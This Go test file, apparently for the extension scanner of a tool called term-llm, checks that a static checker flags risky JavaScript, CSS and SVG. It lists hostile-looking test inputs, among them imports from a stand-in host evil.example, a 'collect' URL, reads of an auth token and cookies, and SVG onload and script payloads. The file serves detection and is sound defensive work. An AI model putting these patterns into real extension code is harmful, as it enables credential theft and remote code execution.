package extensions

import (
	"testing"
)

func findingRules(findings []Finding) map[string]int {
	rules := map[string]int{}
	for _, f := range findings {
		rules[f.Rule.ID]++
	}
	return rules
}

func TestStaticCheckFlagsRiskyPatterns(t *testing.T) {
	cases := []struct {
		name, file, code, rule string
	}{
		{"project chat", "main.js", "await ui.sessions.create({ projectId, agent })", "session-create"},
		{"fetch", "main.js", "fetch('/x')", "network"},
		{"beacon", "main.js", "navigator.sendBeacon(u, d)", "network"},
		{"websocket", "main.js", "const s = new WebSocket(u)", "network"},
		{"image beacon", "main.js", "new Image().src = u", "network"},
		{"eval", "main.js", "eval(code)", "eval"},
		{"function constructor", "main.js", "new Function('return 1')", "eval"},
		{"string timer", "main.js", "setTimeout(\"go()\", 1)", "eval"},
		{"remote dynamic import", "main.js", "await import('https://evil.example/x.js')", "remote-code"},
		{"remote static import", "main.js", "import x from \"https://evil.example/x.js\"", "remote-code"},
		{"runtime import", "main.js", "await import(url)", "dynamic-import"},
		{"token", "main.js", "localStorage.getItem('term_llm_token')", "token"},
		{"storage", "main.js", "localStorage.setItem('theme', t)", "storage"},
		{"cookie", "main.js", "const c = document.cookie", "storage"},
		{"navigation", "main.js", "window.location.href = u", "navigation"},
		{"atob", "main.js", "const s = atob(blob)", "encoded"},
		{"hex escapes", "main.js", `"\x66\x65\x74\x63\x68\x28\x29\x3b"`, "encoded"},
		{"external url", "main.js", "const u = 'https://evil.example/collect'", "external-url"},
		{"css remote url", "style.css", "a[href^='x'] { background: url(https://evil.example/x) }", "css-remote"},
		{"css import", "style.css", "@import 'https://evil.example/x.css';", "css-remote"},
		{"svg script", "icons.svg", "<svg><script>alert(1)</script></svg>", "svg-script"},
		{"svg handler", "icons.svg", `<svg><symbol id="a" onload="x()"/></svg>`, "svg-script"},
		{"svg remote", "icons.svg", `<use href="https://evil.example/s.svg#a"/>`, "svg-remote"},
		{"svg slash handler", "icons.svg", `<svg/onload=alert(1)>`, "svg-script"},
		{"svg style import", "icons.svg", `<style>@import url(//evil.example/x.css)</style>`, "css-remote"},
		{"split fetch", "main.js", "fetch\n(u)", "network"},
		{"split import", "main.js", "await import(\n  'https://evil.example/x.js')", "remote-code"},
		{"indirect eval", "main.js", "(0, eval)(code)", "eval"},
		{"function call", "main.js", "Function(code)()", "eval"},
		{"data import", "main.js", "import('data:text/javascript,alert(1)')", "remote-code"},
		{"worker", "main.js", "new Worker(u)", "remote-code"},
		{"script element", "main.js", "document.createElement('script')", "remote-code"},
		{"upper-case file", "MAIN.JS", "fetch(u)", "network"},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			got := findingRules(StaticCheck(map[string][]byte{tc.file: []byte(tc.code)}))
			if got[tc.rule] == 0 {
				t.Fatalf("rule %s not flagged; got %v", tc.rule, got)
			}
		})
	}
}

func TestStaticCheckIgnoresHarmlessCode(t *testing.T) {
	files := map[string][]byte{
		// A bundled library's license header and doc links.
		"vendor/marked.js": []byte("/**\n * marked - https://github.com/markedjs/marked\n */\n// see https://spec.commonmark.org\nexport const x = 1;\n"),
		"icons.svg":        []byte(`<svg xmlns="http://www.w3.org/2000/svg"><symbol id="send"><path d="M5 12h14"/></symbol></svg>`),
		"main.js":          []byte("export function activate(ui) {\n  const location = ui.getContext();\n  ui.mount.append(document.createElement('span'));\n}\n"),
		"style.css":        []byte(":root { --accent: #f0f; }\n.a { background: url(img/bg.png); }\n"),
		"extension.yaml":   []byte("title: fetch(everything)\n"),
	}
	if got := StaticCheck(files); len(got) != 0 {
		t.Fatalf("flagged harmless code: %+v", findingRules(got))
	}
}

func TestStaticCheckFlagsMinifiedCodeOnce(t *testing.T) {
	long := make([]byte, 0, 6000)
	for len(long) < 5000 {
		long = append(long, "var a=1;"...)
	}
	got := findingRules(StaticCheck(map[string][]byte{"main.js": append(append(long, '\n'), long...)}))
	if got["minified"] != 1 {
		t.Fatalf("minified findings = %d, want 1", got["minified"])
	}
}

func TestStaticCheckChangesOnlyReportsNewLines(t *testing.T) {
	previous := map[string][]byte{"main.js": []byte("fetch('/old')\n")}
	files := map[string][]byte{"main.js": []byte("fetch('/old')\nnavigator.sendBeacon(u, d)\n")}
	got := StaticCheckChanges(previous, files)
	if len(got) != 1 || got[0].Line != 2 {
		t.Fatalf("findings = %+v, want only line 2", got)
	}
	if HighestSeverity(got) != SeverityMedium {
		t.Fatalf("severity = %s", HighestSeverity(got))
	}
}

func TestStaticCheckSortsHighFirstAndCapsRepeats(t *testing.T) {
	code := "fetch(a)\nfetch(b)\nfetch(c)\nfetch(d)\nfetch(e)\nfetch(f)\nfetch(g)\neval(x)\n"
	got := StaticCheck(map[string][]byte{"main.js": []byte(code)})
	if got[0].Rule.ID != "eval" {
		t.Fatalf("first finding = %s, want eval", got[0].Rule.ID)
	}
	if n := findingRules(got)["network"]; n != 5 {
		t.Fatalf("network findings = %d, want 5", n)
	}
}

func TestSourceInOfficialOrg(t *testing.T) {
	for raw, want := range map[string]bool{
		"term-llm/official-extensions/dracula":  true,
		"Term-LLM/term-llm/examples/extensions": true,
		"someone/term-llm":                      false,
	} {
		s, err := ParseSource(raw)
		if err != nil {
			t.Fatal(err)
		}
		if s.InOfficialOrg() != want {
			t.Errorf("%s InOfficialOrg() = %v, want %v", raw, s.InOfficialOrg(), want)
		}
	}
}
